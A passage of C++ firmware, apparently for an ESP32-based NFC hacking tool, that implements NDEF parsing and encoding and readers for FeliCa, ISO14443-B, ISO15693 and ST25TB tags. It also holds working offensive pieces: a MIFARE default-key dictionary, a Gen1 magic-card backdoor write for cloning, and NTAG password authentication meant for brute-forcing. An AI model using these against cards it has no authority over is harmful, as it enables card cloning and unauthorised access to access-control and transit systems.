  if(tnf==0x01&&tl==1&&rec[3]=='T') return ndef_text_out(pl,pll,out,out_len);          // Text
  // Smart Poster (type "Sp"): a nested NDEF message wrapping a URI (+ optional title). Many
  // "URL / phone number" NTAGs ship as Smart Posters, so pull the inner URI out; if none, the
  // inner Text. Short-record sub-records (SR, no ID) — the standard Smart Poster layout.
  if(tnf==0x01&&tl==2&&rec[3]=='S'&&rec[4]=='p'){
    int sp=0, txtKind=0; const uint8_t* txtPl=nullptr; int txtPll=0;
    while(sp+3<=pll){ uint8_t sh=pl[sp]; int stl=pl[sp+1], spll=pl[sp+2]; int spo=3+stl;
      if(sp+spo+spll>pll) break; const uint8_t* stype=pl+sp+3; const uint8_t* spl=pl+sp+spo;
      if((sh&0x07)==0x01 && stl==1 && stype[0]=='U') return ndef_uri_out(spl,spll,out,out_len);
      if((sh&0x07)==0x01 && stl==1 && stype[0]=='T' && !txtPl){ txtPl=spl; txtPll=spll; txtKind=2; }
      sp+=spo+spll; if(sh&0x40) break; }   // ME flag = last record
    if(txtPl) return ndef_text_out(txtPl,txtPll,out,out_len);
    (void)txtKind; return 0; }
  return 0; }
inline int ntag_capacity(int* last_page){ uint8_t c[1]={0x60}; int rl; uint8_t* r=transceive(c,1,&rl,100);
  if(r&&rl>=8&&r[1]==0x04){ switch(r[6]){ case 0x0F: if(last_page)*last_page=39; return 144;
    case 0x11: if(last_page)*last_page=129; return 504; case 0x13: if(last_page)*last_page=225; return 888; } }
  if(last_page)*last_page=15; return 48; }

// --- MIFARE key dictionary (V1 ino:50179; SD /evil/nfc/keys.txt or 12 defaults) ---
static const uint8_t MF_DEFAULT_KEYS[12][6] = {
  {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF},{0xA0,0xA1,0xA2,0xA3,0xA4,0xA5},
  {0xD3,0xF7,0xD3,0xF7,0xD3,0xF7},{0x00,0x00,0x00,0x00,0x00,0x00},
  {0xB0,0xB1,0xB2,0xB3,0xB4,0xB5},{0xAA,0xBB,0xCC,0xDD,0xEE,0xFF},
  {0x1A,0x2B,0x3C,0x4D,0x5E,0x6F},{0x01,0x02,0x03,0x04,0x05,0x06},
  {0x12,0x34,0x56,0x78,0x9A,0xBC},{0x4D,0x3A,0x99,0xC3,0x51,0xDD},
  {0x71,0x4C,0x5C,0x88,0x6E,0x97},{0x58,0x7E,0xE5,0xF9,0x35,0x0F},
};

// V1 mf_load_keys (ino:50179): the SD dictionary /evil/nfc/keys.txt REPLACES the
// built-in keys (each line exactly 12 hex chars = 6 bytes, trimmed). The 12 default
// keys are used ONLY as a fallback when keys.txt is absent or has no valid line
// (V1: `if (MF_KEY_COUNT == 0)`). So when a keys.txt exists, exactly those keys are
// tried, in file order, like V1 — not defaults-then-SD. Flat 6-bytes-per-key store,
// loaded once, capped to bound heap (S3 has no PSRAM).
static std::vector<uint8_t> g_mfKeys;
static void mfKeysEnsure() {
  if (!g_mfKeys.empty()) return;
  auto hv = [](char c)->int{ if(c>='0'&&c<='9')return c-'0'; c|=0x20; if(c>='a'&&c<='f')return c-'a'+10; return -1; };
  File f = evilFS().open("/evil/nfc/keys.txt", FILE_READ);
  if (f) {
    while (f.available() && g_mfKeys.size() < 2000 * 6) {
      String line = f.readStringUntil('\n'); line.trim();
      if (line.length() != 12) continue;   // V1: strict 12-hex-char lines only
      uint8_t k[6]; bool ok = true;
      for (int b = 0; b < 6; b++) { int hi = hv(line[b*2]), lo = hv(line[b*2+1]); if (hi<0||lo<0){ok=false;break;} k[b]=(uint8_t)((hi<<4)|lo); }
      if (ok) for (int b = 0; b < 6; b++) g_mfKeys.push_back(k[b]);
    }
    f.close();
  }
  if (g_mfKeys.empty()) {   // fallback: the 12 built-in defaults (V1 MF_KEY_COUNT==0)
    g_mfKeys.reserve(12 * 6);
    for (int i = 0; i < 12; i++) for (int b = 0; b < 6; b++) g_mfKeys.push_back(MF_DEFAULT_KEYS[i][b]);
  }
}

// ===== Phase 2: FeliCa (NFC-F) / ISO14443-B / ST25TB / Amiibo, byte-exact V1 =====
// (nfc_iso15693_felica.h / nfc_st25tb.h / nfc_amiibo.h; low-level nfc_wr/rr/cmd/
//  transceive -> wr/rr/cmd/transceive here.) ISO15693 stream codec, DESFire
//  ISO-DEP and Calypso are each a dedicated follow-up (see header notes).
static const uint8_t NFCV_MODE_ISO14443B = 0x10;
// ST25R3916 MODE (0x03): om_felica (0x18) | tr_am_am (0x04) = 0x1C.
// FeliCa requires AM modulation (~8-14% dip), NOT 100% OOK (which drops power to the card).
static const uint8_t NFCV_MODE_FELICA = 0x1C;
static const uint8_t NFCV_RATE_106 = 0x00, NFCV_RATE_212 = 0x11;

inline void nfcv_set_mode(uint8_t mode_def, uint8_t bit_rate) {   // V1 nfcv_set_mode
  cmd(NFC_CMD_STOP_ALL);
  if ((mode_def & 0x78) == 0x18) {
    // ST RFAL Poll NFC-F (FeliCa 212 kbps) TX/RX analog configuration for ST25R3916.
    wr(NFC_TX_DRIVER, 0x70);                  // ~12% AM modulation depth (JIS 6319-4 requires 8-14%)
    wr_b(0x28, rr_b(0x28) & ~0x88);           // AUX_MOD: use regulator AM, disable resistive AM
    wr(NFC_AUX_DEF, rr(NFC_AUX_DEF) & ~0x04); // AUX: enable correlator receiver (dis_corr = 0)
    wr(NFC_RX_CONF1, 0x13);                   // 600 kHz LP + 12-80 kHz HP filter for 212 kbps FeliCa
    wr(0x0C, 0x3D);                           // RX_CONF2: AM/PM demod, dynamic squelch, AGC on
    wr(0x0D, 0x00);                           // RX_CONF3: full gain
    wr(0x0E, 0x00);                           // RX_CONF4: no gain reduction
    wr_b(0x0C, 0x54);                         // CORR_CONF1: ST RFAL NFC-F 212 correlator
    wr_b(0x0D, 0x00);                         // CORR_CONF2: default (424 kbps off)
  }
  wr(NFC_MODE_DEF, mode_def); wr(NFC_BIT_RATE, bit_rate);
  cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
  wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5);
  cmd(NFC_CMD_FIELD_ON); delay(10);
}
inline void nfcv_restore_isoa() {   // back to open()'s ISO14443-A tail (including analog regs)
  cmd(NFC_CMD_STOP_ALL);
  wr(NFC_TX_DRIVER, 0xD0);
  wr(NFC_RX_CONF1, 0x04); wr(0x0C, 0xBD); wr(0x0D, 0x00); wr(0x0E, 0x00);
  wr_b(0x0C, 0x51); wr_b(0x0D, 0x00);
  wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); wr(NFC_ISO14443A, 0x00);
  cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
  wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5);
  cmd(NFC_CMD_FIELD_ON); delay(10);
}
inline bool felica_poll(uint8_t idm[8], uint8_t pmm[8], uint16_t* sc_out = nullptr) {
  nfcv_set_mode(NFCV_MODE_FELICA, NFCV_RATE_212);
  // Do NOT include the leading FeliCa length byte (0x06): ST25R3916 auto-prepends LEN
  // and appends CRC when transceive() sends NFC_CMD_TX_CRC (0xC4).
  uint8_t req_sc[] = {0x00, 0xFF, 0xFF, 0x01, 0x00};   // SENSF_REQ: wildcard SC, RC=0x01 (request System Code)
  int rl = 0;
  uint8_t* rx = transceive(req_sc, sizeof req_sc, &rl, 60);
  if (!rx || rl < 18 || rx[1] != 0x01) {
    // Fallback for cards that ignore RC=0x01: poll with RC=0x00 (no request data).
    uint8_t req_basic[] = {0x00, 0xFF, 0xFF, 0x00, 0x00};
    rx = transceive(req_basic, sizeof req_basic, &rl, 60);
  }
  bool ok = false;
  if (rx && rl >= 18 && rx[1] == 0x01) {
    memcpy(idm, rx + 2, 8);
    memcpy(pmm, rx + 10, 8);
    if (sc_out) *sc_out = (rl >= 20 && rx[0] >= 0x14) ? (uint16_t)(((uint16_t)rx[18] << 8) | rx[19]) : 0;
    ok = true;
  }
  nfcv_restore_isoa();
  return ok;
}
inline const char* felicaTypeName(uint16_t sc) {
  if (sc == 0x88B4) return "FeliCa Lite / Lite-S";
  if (sc == 0x0003) return "FeliCa (Suica/Transit)";
  if (sc == 0xFE00) return "FeliCa (Common Area)";
  if (sc == 0x12FC) return "NFC-F (NDEF)";
  return "FeliCa (NFC-F)";
}

// ---- FeliCa Lite-S (RC-S966) CRC-16 + readable memory block dumper ----
struct FelicaBlock {
  uint8_t addr;
  bool    valid;
  uint8_t data[16];
};
static constexpr int FELICA_LITES_MAX_BLOCKS = 24;
// Readable Lite-S blocks (SPAD0-13 + REG + system info blocks).
// Skips write-only CK (0x87) and dynamic MAC/CRC blocks (0x81, 0x91, 0xA0).
static constexpr uint8_t FELICA_LITES_ADDRS[FELICA_LITES_MAX_BLOCKS] = {
  0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07,
  0x08, 0x09, 0x0A, 0x0B, 0x0C, 0x0D, 0x0E,
  0x80, 0x82, 0x83, 0x84, 0x85, 0x86, 0x88, 0x90, 0x92
};
// Flipper Zero FelicaFileSystem 28-block slot order (matches flipperzero-firmware felica.h).
static constexpr int FELICA_FLIPPER_BLOCKS = 28;
static constexpr uint8_t FELICA_FLIPPER_ADDRS[FELICA_FLIPPER_BLOCKS] = {
  0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07,
  0x08, 0x09, 0x0A, 0x0B, 0x0C, 0x0D, 0x0E,
  0x80, 0x81, 0x82, 0x83, 0x84, 0x85, 0x86, 0x87, 0x88,
  0x90, 0x91, 0x92, 0xA0
};
// Human-readable IC name from PMm[1] (IC Type), matching Flipper Zero's felica_get_ic_name().
inline const char* felicaIcTypeName(const uint8_t pmm[8]) {
  switch (pmm[1]) {
    case 0xF0: return "FeliCa Lite RC-S965";
    case 0xF1: return "FeliCa Lite-S RC-S966";
    case 0xF2: return "FeliCa Link RC-S967, Lite-S Mode or Lite-S HT Mode";
    case 0xE0: return "FeliCa Plug RC-S926, NFC Dynamic Tag";
    case 0xE1: return "FeliCa Link RC-S967, Plug Mode";
    case 0x0B: return "FeliCa Standard RC-S9X4, Japan Transit IC";
    case 0x0C: return "FeliCa Standard RC-S954";
    case 0x0D: return "FeliCa Standard RC-S960";
    case 0x20: return "FeliCa Standard RC-S962";
    case 0x31: return "FeliCa Standard RC-S104, Japan Transit IC";
    case 0x32: return "FeliCa Standard RC-SA00/1";
    case 0x36: return "FeliCa Standard RC-SA04/1, Japan Transit IC";
    default:
      if (pmm[1] >= 0x10 && pmm[1] <= 0x1F) return "FeliCa Mobile IC";
      if (pmm[1] <= 0x48 || pmm[1] == 0xA2) return "FeliCa Standard";
      return "FeliCa";
  }
}
// Standard FeliCa CRC-16/CCITT (poly 0x1021, init 0x0000, MSB-first).
inline uint16_t felica_crc16(const uint8_t* data, int len) {
  uint16_t crc = 0x0000;
  for (int i = 0; i < len; i++) {
    crc ^= (uint16_t)data[i] << 8;
    for (int b = 0; b < 8; b++) crc = (crc & 0x8000) ? (uint16_t)((crc << 1) ^ 0x1021) : (uint16_t)(crc << 1);
  }
  return crc;
}
// Read one 16-byte FeliCa Lite-S block (caller must already be in FeliCa 212 kbps mode).
inline bool felica_read_block(const uint8_t idm[8], uint8_t blk_addr, uint8_t out16[16]) {
  // No leading LEN byte: transceive() uses NFC_CMD_TX_CRC which auto-prepends LEN.
  uint8_t tx[15];
  tx[0] = 0x06;                          // Read Without Encryption
  memcpy(tx + 1, idm, 8);
  tx[9]  = 0x01;                         // 1 service
  tx[10] = 0x0B; tx[11] = 0x00;          // Service Code 0x000B (read-only, little-endian)
  tx[12] = 0x01;                         // 1 block
  tx[13] = 0x80; tx[14] = blk_addr;      // 2-byte block list element (service idx 0)
  int rl = 0;
  uint8_t* rx = transceive(tx, sizeof(tx), &rl, 40);
  if (rx && rl >= 29 && rx[1] == 0x07 && memcmp(rx + 2, idm, 8) == 0 &&
      rx[10] == 0x00 && rx[11] == 0x00 && rx[12] >= 1) {
    memcpy(out16, rx + 13, 16);
    return true;
  }
  return false;
}
// Dump all readable blocks from a FeliCa Lite-S card (returns count of valid blocks).
inline int felica_dump_lites(const uint8_t idm[8], FelicaBlock* blocks, int max_blocks, uint16_t* sc_inout = nullptr) {
  int count = (max_blocks < FELICA_LITES_MAX_BLOCKS) ? max_blocks : FELICA_LITES_MAX_BLOCKS;
  nfcv_set_mode(NFCV_MODE_FELICA, NFCV_RATE_212);
  int ok = 0;
  for (int i = 0; i < count; i++) {
    uint8_t addr = FELICA_LITES_ADDRS[i];
    blocks[i].addr = addr;
    blocks[i].valid = false;
    memset(blocks[i].data, 0, 16);
    if (felica_read_block(idm, addr, blocks[i].data)) {
      blocks[i].valid = true;
      ok++;
      if (addr == 0x85 && sc_inout && *sc_inout == 0) {
        *sc_inout = (uint16_t)(((uint16_t)blocks[i].data[0] << 8) | blocks[i].data[1]);
      }
    } else if (i == 0) {
      // Quick probe for non-Lite-S cards (e.g. transit cards) so we don't stall on 24 timeouts.
      uint8_t tmp[16];
      if (!felica_read_block(idm, 0x82, tmp)) break;
    }
  }
  nfcv_restore_isoa();
  return ok;
}
inline bool isob_poll(uint8_t pupi[4]) {   // V1 nfcv_isob_poll (REQB -> ATQB)
  nfcv_set_mode(NFCV_MODE_ISO14443B, NFCV_RATE_106);
  uint8_t reqb[] = {0x05,0x00,0x00}; int rl = 0;
  uint8_t* rx = transceive(reqb, sizeof reqb, &rl, 60); bool ok = false;
  if (rx && rl >= 12 && rx[0] == 0x50) { memcpy(pupi, rx+1, 4); ok = true; }
  nfcv_restore_isoa(); return ok;
}

// ---- ISO15693 (NFC-V) subcarrier-stream reader, V1 nfc_iso15693_felica.h --------------
// Software 1-of-4 PPM TX + software subcarrier decode (no HW framer), CRC16 0x8408. V1 itself
// flags this "usually fails on HW"; ported for code parity, isolated to the ISO-V/F/B scan.
// The RX bit-packing is the HW-tuning point (verify with a PM3 'hf 15 sniff' if a tag replies
// but decode fails). Space-B registers use the 0xFB prefix.
inline uint16_t iso15693_crc(const uint8_t* data, int len) {
  uint16_t crc = 0xFFFF;
  for (int i = 0; i < len; i++) { crc ^= data[i];
    for (int b = 0; b < 8; b++) crc = (crc & 1) ? (crc >> 1) ^ 0x8408 : (crc >> 1); }
  return ~crc;
}
inline void nfcv15_mode_on() {
  cmd(NFC_CMD_STOP_ALL);
  wr(0x03, 0xE0); wr(0x09, 0x38); wr(0x0B, 0x13); wr(0x0C, 0x2D); wr(0x0D, 0x00); wr(0x0E, 0x00);
  wr_b(0x0C, 0x13); wr_b(0x0D, 0x01);
  uint8_t am = rr_b(0x08); wr_b(0x08, am & ~0x88);
  wr(NFC_ISO14443A, 0x00);
  cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
  wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5); cmd(NFC_CMD_FIELD_ON); delay(10);
}
inline bool nfcv15_tx(const uint8_t* data, int len) {
  static const uint8_t lut[4] = {0x02, 0x08, 0x20, 0x80};
  uint8_t enc[1 + 64*4 + 1]; if (len > 64) len = 64; int ei = 0;
  enc[ei++] = 0x21;
  for (int i = 0; i < len; i++) for (int p = 0; p < 4; p++) enc[ei++] = lut[(data[i] >> (p * 2)) & 0x03];
  enc[ei++] = 0x04;
  cmd(NFC_CMD_CLEAR_FIFO); fifo_w(enc, ei);
  int bits = ei << 3; wr(NFC_TX_BYTES1, (bits >> 8) & 0xFF); wr(NFC_TX_BYTES1 + 1, bits & 0xFF);
  rr(NFC_IRQ_MAIN); cmd(NFC_CMD_TX_NO_CRC);
  unsigned long dl = millis() + 20;
  while (millis() < dl) { if (rr(NFC_IRQ_MAIN) & 0x08) return true; delayMicroseconds(50); }
  return true;
}
inline int nfcv15_rx(uint8_t* out, int maxout, int timeout_ms) {
  unsigned long dl = millis() + timeout_ms; bool got = false;
  while (millis() < dl) { if (rr(NFC_IRQ_MAIN) & 0x10) { got = true; break; } delay(1); }
  if (!got) return 0;
  uint8_t raw[320]; int rn = fifo_r(raw, sizeof(raw)); if (rn < 2) return 0;
  int totbits = rn * 8;
  auto getbit = [&](int i) -> int { return (raw[i >> 3] >> (i & 7)) & 1; };
  auto val = [&](int o, int n) -> int { int v = 0; for (int k = 0; k < n; k++) v |= getbit(o + k) << k; return v; };
  if (totbits < 5 || (val(0, 5) & 0x1F) != 0x17) return 0;
  int o = 5, nbits = 0; uint8_t cur = 0; memset(out, 0, maxout);
  while (o + 2 <= totbits && (nbits >> 3) < maxout) {
    if (o + 5 <= totbits && (val(o, 5) & 0x1F) == 0x1D) break;
    int v = val(o, 2) & 0x03;
    if (v == 0x02) cur |= (1 << (nbits & 7));
    nbits++;
    if ((nbits & 7) == 0) { out[(nbits >> 3) - 1] = cur; cur = 0; }
    o += 2;
  }
  if (nbits & 7) out[nbits >> 3] = cur;
  return (nbits + 7) >> 3;
}
inline int nfcv15_xcv(const uint8_t* c, int clen, uint8_t* resp, int maxresp, int timeout_ms) {
  uint8_t frame[66]; if (clen > 64) return -1; memcpy(frame, c, clen);
  uint16_t crc = iso15693_crc(frame, clen); frame[clen] = crc & 0xFF; frame[clen+1] = (crc >> 8) & 0xFF;
  nfcv15_tx(frame, clen + 2);
  uint8_t rx[320]; int rn = nfcv15_rx(rx, sizeof(rx), timeout_ms);
  if (rn < 3) return 0;
  uint16_t rc = iso15693_crc(rx, rn - 2);
  int n = rn - 2; if (n > maxresp) n = maxresp;
  memcpy(resp, rx, n);
  if ((rx[rn-2] != (rc & 0xFF)) || (rx[rn-1] != ((rc >> 8) & 0xFF))) return -n;
  return n;
}
inline bool iso15693_inventory(uint8_t uid[8]) {   // V1 nfcv_iso15693_inventory (flags 0x26, Inv 0x01, mask 0)
  nfcv15_mode_on();
  uint8_t c[3] = {0x26, 0x01, 0x00}; uint8_t resp[16];
  int n = nfcv15_xcv(c, 3, resp, sizeof resp, 20);
  bool ok = false;
  if (n >= 10) { for (int i = 0; i < 8; i++) uid[i] = resp[9 - i]; ok = true; }   // UID LSB-first -> MSB-first
  nfcv_restore_isoa();
  return ok;
}

inline bool st25tb_begin(uint8_t uid[8]) {   // V1 nfc_st25tb.h: Initiate+Select+Get_UID
  nfcv_set_mode(NFCV_MODE_ISO14443B, NFCV_RATE_106);
  int rl = 0; uint8_t ini[2] = {0x06,0x00}; uint8_t* r = transceive(ini, 2, &rl, 60);
  if (!r || rl < 1) return false; uint8_t cid = r[0];
  uint8_t sel[2] = {0x0E, cid}; r = transceive(sel, 2, &rl, 60); if (!r || rl < 1) return false;
  uint8_t g = 0x0B; r = transceive(&g, 1, &rl, 60);
  if (r && rl >= 8) { for (int i = 0; i < 8; i++) uid[i] = r[7-i]; return true; }
  return false;
}
inline bool st25tb_read_block(uint8_t addr, uint8_t out[4]) {   // V1 st25_read_block (0x08)
  uint8_t c[2] = {0x08, addr}; int rl = 0; uint8_t* r = transceive(c, 2, &rl, 60);
  if (r && rl >= 4) { memcpy(out, r, 4); return true; } return false;
}

// --- Magic Card (Gen1) backdoor write, V1 nfc_magic_* (ino:50618) verbatim ---
inline bool magic_wakeup() {
  cmd(NFC_CMD_STOP_ALL); delay(1);
  wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); wr(NFC_ISO14443A, 0x00);
  cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
  wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5);
  cmd(NFC_CMD_FIELD_ON); delay(50);
  uint8_t halt_cmd[2] = {0x50, 0x00};
  cmd(NFC_CMD_CLEAR_FIFO); fifo_w(halt_cmd, 2); set_tx_len(2); cmd(NFC_CMD_TX_CRC); delay(5);
  rr(0x1A); rr(0x1B); rr(NFC_IRQ_ERR); rr(NFC_IRQ_TGT);
  cmd(NFC_CMD_CLEAR_FIFO);
  uint8_t wupc = 0x40; fifo_w(&wupc, 1);
  wr(NFC_TX_BYTES1, 0); wr(NFC_TX_BYTES1 + 1, 7);   // 7-bit short frame
  cmd(NFC_CMD_TX_NO_CRC);
  unsigned long dl = millis() + 20;
  while (millis() < dl) { if (rr(0x1A) & 0x10) break; delayMicroseconds(200); }
  if (rr(NFC_FIFO_STA1) < 1) return false;
  uint8_t resp; fifo_r(&resp, 1);
  if (resp != 0x0A && resp != 0x04 && resp != 0x40 && resp != 0x44) return false;
  uint8_t cmd43 = 0x43; int rl; uint8_t* r = transceive(&cmd43, 1, &rl, 50);
  return r && rl >= 1 && r[0] == 0x0A;
}
inline bool magic_write_block(uint8_t block, const uint8_t* data16) {
  uint8_t c[2] = {0xA0, block}; int rl;
  uint8_t* resp = transceive(c, 2, &rl, 100);
  if (!resp || rl < 1 || (resp[0] & 0x0F) != 0x0A) return false;
  resp = transceive(data16, 16, &rl, 100);
  return resp && rl >= 1 && (resp[0] & 0x0F) == 0x0A;
}
inline void magic_halt() { uint8_t h[2] = {0x50, 0x00}; int rl; transceive(h, 2, &rl, 10); }

// Ultralight/NTAG page write (0xA2 + page + 4 bytes, ACK nibble 0x0A).
inline bool ul_write_page(uint8_t page, const uint8_t* data4) {
  uint8_t c[6] = {0xA2, page, data4[0], data4[1], data4[2], data4[3]}; int rl;
  uint8_t* r = transceive(c, 6, &rl, 60);
  return r && rl >= 1 && (r[0] & 0x0F) == 0x0A;
}

// ===== Ultralight / NTAG toolkit (byte-exact port of src/nfc_ultralight.h) =====
// GET_VERSION 0x60, READ 0x30, READ_CNT 0x39, GET_SIG 0x3C, PWD_AUTH 0x1B. These
// are the offensive extras the "Ultralight/NTAG" menu item needs (type-ID, tamper
// counter, ECC originality signature, password brute-force).
struct UlType { const char* name; int total; int user_start; int user_end; bool has_version; bool has_pwd; };
inline UlType ul_identify(const uint8_t* v, int vlen) {   // from GET_VERSION response
  UlType t = { "Ultralight EV1", 20, 4, 15, true, true };
  if (vlen < 7) { UlType u = { "Ultralight (MF0ICU1)", 16, 4, 15, false, false }; return u; }
  uint8_t prod = v[2], stor = v[6];
  if (prod == 0x03) {   // Ultralight EV1
    if (stor == 0x0B)      { UlType u = { "UL EV1 MF0UL11 (48B)",  20, 4, 15, true, true }; return u; }
    else if (stor == 0x0E) { UlType u = { "UL EV1 MF0UL21 (128B)", 41, 4, 35, true, true }; return u; }
    UlType u = { "Ultralight EV1", 20, 4, 15, true, true }; return u;
  }
  if (prod == 0x04) {   // NTAG21x
    if (stor == 0x0F)      { UlType u = { "NTAG213", 45,  4, 39,  true, true }; return u; }
    else if (stor == 0x11) { UlType u = { "NTAG215", 135, 4, 129, true, true }; return u; }
    else if (stor == 0x13) { UlType u = { "NTAG216", 231, 4, 225, true, true }; return u; }
    UlType u = { "NTAG21x", 45, 4, 39, true, true }; return u;
  }
  return t;
}
inline UlType ul_identify_legacy() { UlType u = { "Ultralight (MF0ICU1)", 16, 4, 15, false, false }; return u; }
inline int ul_read16(uint8_t page, uint8_t* out16) {   // READ 0x30 -> 16 B (4 pages)
  uint8_t c[2] = { 0x30, page }; int rl = 0; uint8_t* r = transceive(c, 2, &rl, 100);
  if (r && rl >= 16) { memcpy(out16, r, 16); return 16; } return 0;
}
inline int ul_get_version(uint8_t* out8) {   // GET_VERSION 0x60 -> up to 8 B
  uint8_t c[1] = { 0x60 }; int rl = 0; uint8_t* r = transceive(c, 1, &rl, 100);
  if (r && rl >= 7) { int n = rl > 8 ? 8 : rl; memcpy(out8, r, n); return n; } return 0;
}
inline int ul_read_cnt(uint8_t idx, uint8_t* out3) {   // READ_CNT 0x39 -> 3-byte counter
  uint8_t c[2] = { 0x39, idx }; int rl = 0; uint8_t* r = transceive(c, 2, &rl, 100);
  if (r && rl >= 3) { memcpy(out3, r, 3); return 3; } return 0;
}
inline int ul_get_sig(uint8_t* out32) {   // GET_SIG 0x3C 0x00 -> 32-byte ECC signature
  uint8_t c[2] = { 0x3C, 0x00 }; int rl = 0; uint8_t* r = transceive(c, 2, &rl, 150);
  if (r && rl >= 32) { memcpy(out32, r, 32); return 32; } return 0;
}
inline bool ul_pwd_auth(const uint8_t* pwd4, uint8_t* pack2) {   // PWD_AUTH 0x1B -> PACK[2]
  uint8_t c[5] = { 0x1B, pwd4[0], pwd4[1], pwd4[2], pwd4[3] }; int rl = 0;
  uint8_t* r = transceive(c, 5, &rl, 100);
  if (r && rl >= 2) { pack2[0] = r[0]; pack2[1] = r[1]; return true; } return false;
}
inline bool ul_parse_pwd_line(const char* s, uint8_t* out4) {   // "FFFFFFFF" -> 4 bytes
  int got = 0; uint8_t b = 0; int nib = 0;
  for (const char* p = s; *p && got < 4; ++p) { char c = *p; int v;
    if      (c >= '0' && c <= '9') v = c - '0';
    else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
    else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
    else continue;
    b = (uint8_t)((b << 4) | v); if (++nib == 2) { out4[got++] = b; b = 0; nib = 0; } }
  return got == 4;
}

// ===== NDEF record encoders (byte-exact V1 ino:51143-51302) =====
// Build one NDEF record of the requested kind; nfc_ndef_wrap_tlv wraps it in the
// Type-2 TLV (0x03 len .. 0xFE) the tag stores from page 4. Return <=0 on overflow.
inline int ndef_encode_url(const char* url, uint8_t* out, int max_len) {
  uint8_t prefix = 0x00; int skip = 0;
  if      (strncmp(url, "https://www.", 12) == 0) { prefix = 0x02; skip = 12; }
  else if (strncmp(url, "http://www.", 11) == 0)  { prefix = 0x01; skip = 11; }
  else if (strncmp(url, "https://", 8) == 0)      { prefix = 0x04; skip = 8; }
  else if (strncmp(url, "http://", 7) == 0)       { prefix = 0x03; skip = 7; }
  else if (strncmp(url, "tel:", 4) == 0)          { prefix = 0x05; skip = 4; }
  else if (strncmp(url, "mailto:", 7) == 0)       { prefix = 0x06; skip = 7; }
  int text_len = strlen(url + skip); int payload_len = 1 + text_len;
  if (4 + payload_len > max_len) return 0;
  out[0] = 0xD1; out[1] = 0x01; out[2] = (uint8_t)payload_len; out[3] = 0x55; out[4] = prefix;
  memcpy(out + 5, url + skip, text_len); return 4 + payload_len;
}
inline int ndef_encode_text(const char* text, uint8_t* out, int max_len) {
  int text_len = strlen(text); int payload_len = 3 + text_len;
  if (4 + payload_len > max_len) return 0;
  out[0] = 0xD1; out[1] = 0x01; out[2] = (uint8_t)payload_len; out[3] = 0x54;
  out[4] = 0x02; out[5] = 'e'; out[6] = 'n'; memcpy(out + 7, text, text_len); return 4 + payload_len;
}
inline int ndef_encode_wifi(const char* ssid, const char* pass, uint8_t* out, int max_len) {
  int sl = strlen(ssid), pl = pass ? strlen(pass) : 0; bool open = (pl == 0);
  if (sl > 32) sl = 32; if (pl > 64) pl = 64; // clamp to 802.11/WSC limits before memcpy (in[200]/pay[220])
  uint8_t in[200]; int ic = 0;
  in[ic++]=0x10; in[ic++]=0x26; in[ic++]=0x00; in[ic++]=0x01; in[ic++]=0x01;
  in[ic++]=0x10; in[ic++]=0x45; in[ic++]=(sl>>8)&0xff; in[ic++]=sl&0xff; memcpy(in+ic,ssid,sl); ic+=sl;
  in[ic++]=0x10; in[ic++]=0x03; in[ic++]=0x00; in[ic++]=0x02; in[ic++]=0x00; in[ic++]=open?0x01:0x20;
  in[ic++]=0x10; in[ic++]=0x0F; in[ic++]=0x00; in[ic++]=0x02; in[ic++]=0x00; in[ic++]=open?0x01:0x08;
  in[ic++]=0x10; in[ic++]=0x27; in[ic++]=(pl>>8)&0xff; in[ic++]=pl&0xff; if(pl){memcpy(in+ic,pass,pl); ic+=pl;}
  in[ic++]=0x10; in[ic++]=0x20; in[ic++]=0x00; in[ic++]=0x06; memset(in+ic,0,6); ic+=6;
  uint8_t pay[220]; int pc=0;
  pay[pc++]=0x10; pay[pc++]=0x0E; pay[pc++]=(ic>>8)&0xff; pay[pc++]=ic&0xff; memcpy(pay+pc,in,ic); pc+=ic;
  const char* mime="application/vnd.wfa.wsc"; int tl=strlen(mime);
  if (pc > 255 || 3+tl+pc > max_len) return 0;
  int o=0; out[o++]=0xD2; out[o++]=(uint8_t)tl; out[o++]=(uint8_t)pc;
  memcpy(out+o,mime,tl); o+=tl; memcpy(out+o,pay,pc); o+=pc; return o;
}
inline int ndef_encode_vcard(const char* name, const char* phone, uint8_t* out, int max_len) {
  char vc[220];
  int n = snprintf(vc, sizeof vc, "BEGIN:VCARD\r\nVERSION:3.0\r\nN:%s\r\nFN:%s\r\nTEL:%s\r\nEND:VCARD\r\n", name, name, phone);
  // snprintf returns the UNtruncated length: for long name/phone n can be 220..255 (passes n>255) while
  // only sizeof(vc)-1 bytes were actually written -> the memcpy below would over-read the stack. Clamp.
  if (n >= (int)sizeof vc) n = (int)sizeof vc - 1;
  const char* mime="text/vcard"; int tl=strlen(mime);
  if (n<=0 || n>255 || 3+tl+n > max_len) return 0;
  int o=0; out[o++]=0xD2; out[o++]=(uint8_t)tl; out[o++]=(uint8_t)n;
  memcpy(out+o,mime,tl); o+=tl; memcpy(out+o,vc,n); o+=n; return o;
}
inline int ndef_encode_aar(const char* pkg, uint8_t* out, int max_len) {
  const char* typ="android.com:pkg"; int tl=strlen(typ); int pl=strlen(pkg);
  if (pl>255 || 3+tl+pl > max_len) return 0;
  int o=0; out[o++]=0xD4; out[o++]=(uint8_t)tl; out[o++]=(uint8_t)pl;
  memcpy(out+o,typ,tl); o+=tl; memcpy(out+o,pkg,pl); o+=pl; return o;
}
inline int ndef_wrap_tlv(const uint8_t* record, int rec_len, uint8_t* out, int max_len) {
  int pos = 0; (void)max_len; out[pos++] = 0x03;
  if (rec_len < 0xFF) out[pos++] = (uint8_t)rec_len;
  else { out[pos++] = 0xFF; out[pos++] = (rec_len >> 8) & 0xFF; out[pos++] = rec_len & 0xFF; }
  memcpy(out + pos, record, rec_len); pos += rec_len; out[pos++] = 0xFE;
